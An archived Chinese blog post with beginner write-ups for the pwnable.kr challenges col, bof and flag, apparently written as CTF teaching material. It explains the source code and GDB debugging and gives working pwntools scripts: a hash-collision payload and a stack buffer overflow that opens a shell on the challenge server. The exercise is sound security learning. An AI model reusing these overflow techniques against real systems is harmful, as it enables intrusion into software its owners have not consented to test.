---
title: PWNable.kr 肥肠适合初学者
author: i
blog_name: Zoee
blog_url: https://i.cauchy.top/
source_url: https://i.cauchy.top/2023/07/pwnablekr
published_at: '2023-07-02'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- OS
- PWN
- Fun
- CS
summary: 'col ssh 连上执行ls -la看看(-la参数可以浏览文件属性) cat col.c查看源文件 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24
  25 26 27 28 29 30 31 #include <stdio.h> #inclu...'
license: 版权归原作者所有
content_hash: sha256:cf534a3c7d7c6c11fb51c70aa4a12b521e50224c2f0964d77e1ecfd23a2ce759
---

> **原文标题**：PWNable.kr 肥肠适合初学者
> **作者 / 博客**：i（[Zoee](https://i.cauchy.top/)）
> **原文链接**：<https://i.cauchy.top/2023/07/pwnablekr>
> **发布日期**：2023-07-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

July 2, 2023

[#OS](/tags/OS/)
[#PWN](/tags/PWN/)
[#Fun](/tags/Fun/)
[#CS](/tags/CS/)

26 min read

目录

### col

`ssh` 连上执行`ls -la`看看(`-la`参数可以浏览文件属性)

![](./images/01.webp)

`cat col.c`查看源文件

```
#include <stdio.h>
#include <string.h>
unsigned long hashcode = 0x21DD09EC;
unsigned long check_password(const char* p){
	int* ip = (int*)p;
	int i;
	int res=0;
	for(i=0; i<5; i++){
		res += ip[i];
	}
	return res;
}

int main(int argc, char* argv[]){
	if(argc<2){
		printf("usage : %s [passcode]\n", argv[0]);
		return 0;
	}
	if(strlen(argv[1]) != 20){
		printf("passcode length should be 20 bytes\n");
		return 0;
	}

	if(hashcode == check_password( argv[1] )){
		system("/bin/cat flag");
		return 0;
	}
	else
		printf("wrong passcode.\n");
	return 0;
}
```

分析出需要执行 `col` 这个程序时传参, 而且参数需要20bytes长, 同时要求参数经过 `check_password()` 后等于 `hashcode` 变量

先来分析此处

```c
int main(int argc, char* argv[])
```

此处英文复制[StackOverflow](https://stackoverflow.com/questions/3898021/regarding-mainint-argc-char-argv) 介绍`C`语言的`main()`的参数
Those are for passing arguments to your program, for example from command line, when a program is invoked

```shell
$ gcc mysort.c -o mysort
$ mysort 2 8 9 1 4 5
```

Above, the program mysort is executed with some command line parameters. Inside main( int argc, char * argv[]), this would result in

Argument Count, argc = 7
since there are 7 arguments (counting the program), and

Argument Vector, argv[] = { “mysort”, “2”, “8”, “9”, “1”, “4”, “5” };
Following is a complete example.

```shell
$ cat mysort.c
```

```
#include <stdio.h>
int main( int argc, char * argv [] ) {
    printf( "argc = %d\n", argc );
    for( int i = 0; i < argc; ++i ) {
        printf( "argv[ %d ] = %s\n", i, argv[ i ] );
    }
}
```

```
$ gcc mysort.c -o mysort
$ ./mysort 2 8 9 1 4 5
argc = 7
argv[ 0 ] = ./mysort
argv[ 1 ] = 2
argv[ 2 ] = 8
argv[ 3 ] = 9
argv[ 4 ] = 1
argv[ 5 ] = 4
argv[ 6 ] = 5
[The char strings "2", "8" etc. can be converted to number using some character to number conversion function, e.g. atol() (link)]
```

接着分析这里

```
unsigned long hashcode = 0x21DD09EC;
unsigned long check_password(const char* p){
	int* ip = (int*)p;
	int i;
	int res=0;
	for(i=0; i<5; i++){
		res += ip[i];
	}
	return res;
}
```

```c
unsigned long hashcode = 0x21DD09EC;
```

这行代码定义了一个无符号长整型变量`hashcode`，并将其初始化为十六进制值`0x21DD09EC`。

```c
unsigned long check_password(const char* p){
```

这行代码定义了一个名为`check_password`的函数，它接受一个指向常量字符的指针`p`作为参数，并返回一个无符号长整型值。

```c
    int* ip = (int*)p;
```

这行代码将指针`p`强制转换为指向整型的指针`ip`。

```c
    for(i=0; i<5; i++){
        res += ip[i];
    }
```

这个`for`循环将对`ip`指向的整型数组进行迭代，从索引0到索引4。在每次迭代中，将数组元素的值加到`res`中。

```c
    return res;
}
```

这行代码将最终的结果`res`作为函数的返回值。

##### 分析结束 构造 `payload`

##### 小端序转大端序，这里直接用 `pwntools` 转换了, 不过还是放一下转换代码

```
#include <stdio.h>

unsigned int littleEndianToBigEndian(unsigned int value) {
    unsigned int result = ((value >> 24) & 0xFF) |
                          ((value >> 8) & 0xFF00) |
                          ((value << 8) & 0xFF0000) |
                          ((value << 24) & 0xFF000000);
    return result;
}

int main() {
    unsigned int value = 0x1dd905e8;
    unsigned int bigEndianValue = littleEndianToBigEndian(value);

    printf("Little Endian Value: 0x%08X\n", value);
    printf("Big Endian Value:    0x%08X\n", bigEndianValue);

    return 0;
}
```

##### 构造 `payload`

```
#!/usr/bin/python3
# Author: Zoee
from pwn import *

r = ssh("col","pwnable.kr",password = "guest",port = 2222)
# payload = p32(0x6c5cec8)*4 + p32(0x6c5cecc)
hashcode = 0x21DD09EC
商, 余 = divmod(hashcode, 5)
payload = p32(商)*4 + p32(商+余) # 小端序
# print(payload)
p = r.process(executable = "./col",argv = ["col",payload])

print(p.recvall())

p.close()
r.close()
```

![](./images/02.webp)

###### solve~

### bof

#### 从下载 审计源码 直接执行 [checksec看保护] gdb [反汇编disas] [看栈指针x/50wx $esp算偏移（填充）「小技巧unpack()」] 写exp[打本地|打远程]

> 视频讲解：【[PWNable题解] 第三题 bof】 <https://www.bilibili.com/video/BV1bm4y1Y72d/>

###### wp

首先获取bof文件：

```
     curl http://pwnable.kr/bin/bof > bof
```

使其可执行：

```
     chmod +x ./bof
```

在gdb中打开它

```
     gdb ./bof
```

开始调试

```
     (gdb)  start
```

使用`si`（ `stepi`, aka `si`. it steps by one machine instruction.）直到到达“func”，然后使用`ni`（单步运行指令）直到您输入文本。 输入 32 个`A`进行填充缓冲区。 继续，直到到达行 `cmpl $0xcafebabe,0x8(%ebp)`

> 解释: 在GDB（GNU调试器）中，`si`和`ni`是用于单步执行程序的命令。

> > - `si`代表"step instruction"（单步执行指令），它用于逐条执行程序的指令。当您在调试过程中使用`si`命令时，GDB将执行当前指令并停在下一条指令上，允许您逐步跟踪程序的执行。

> > - `ni`代表"next instruction"（下一条指令），它也用于逐条执行程序的指令。但与`si`不同的是，`ni`命令会跳过函数调用，直接执行下一条指令。这意味着如果当前指令是一个函数调用，`ni`将会将程序执行到函数的返回处，而不会进入函数内部。

> > 这两个命令在调试过程中非常有用。您可以使用它们来逐步执行程序，观察变量的值、程序流程和执行路径。通过交替使用`si`和`ni`命令，您可以逐步探查程序的执行过程，并在需要时检查变量和调用堆栈。

接下来使用 `x/1s $eax` （审查 1 字节、格式字符串、寄存器 `%eax` 的位置）
找到缓冲区开始的位置）。 我们可以在 `disas func` 中查看 `key` 位于 `0x8(%ebp)`。 我们通过 `x/1b ($ebp + 0x8)` 。 找出缓冲区开始位置与 `key` 的位置：`x/1w ($ebp + 0x8 - $eax)` 它将打印以字节为单位的差异。

```
     (python -c "print <diff>*'A'+'\xbe\xba\xfe\xca'";cat) | nc pwnable.kr 9000
     ls
     cat flag
```

######

#### exp

```
from pwn import *
import sys
import argparse

context.log_level = 'debug'

path_to_elf = '/home/user/PWN/PWNable_kr/3_bof/bof'
elf = ELF(path_to_elf)
libc = elf.libc

ip = sys.argv[1]
# sys.argv[0] 为当前文件名
if len(sys.argv[1]) < 5:
	port = 0
else:
    port = int(sys.argv[2])

if port == 0:
	p = process(path_to_elf)
else:
	p = remote(ip, port)

sla = lambda x,y : p.sendlineafter(x,y)
sa  = lambda x,y : p.sendafter(x,y)
ru  = lambda x   : p.recvuntil(x)

def g(arg=''):
	if port != 0:
		return
	gdb.attach(p, arg)
	raw_input()

key = 0xcafebabe
payload = (b'A' * 4) * (3 * 4 + 1) + p32(key)

p.recvuntil('w me : \n'.encode())
p.sendline(payload)

p.interactive()
```

### flag

curl -> file -> run -> gdb -> upx is found through the ‘strings’ ->
gdb generate core dump -> get upx unpack -> strings check(strings “-n 15” flag-core | less) ->
find the key

---

[#OS](/tags/OS/)
[#PWN](/tags/PWN/)
[#Fun](/tags/Fun/)
[#CS](/tags/CS/)

### Similar articles:

- [CSAPP](/2023/05/csapp/)
- [深渊大学 OS PA](/2023/05/szu-os-pa/)
- [2023 UIUCCTF 部分题解 (内含busybox)](/2023/07/2023-uiucctf/)
- [SGMW(上汽五菱) CTF](/2023/06/sgmw-ctf/)
- [侧信道和嵌入式访问控制](/2023/03/side-channels/)
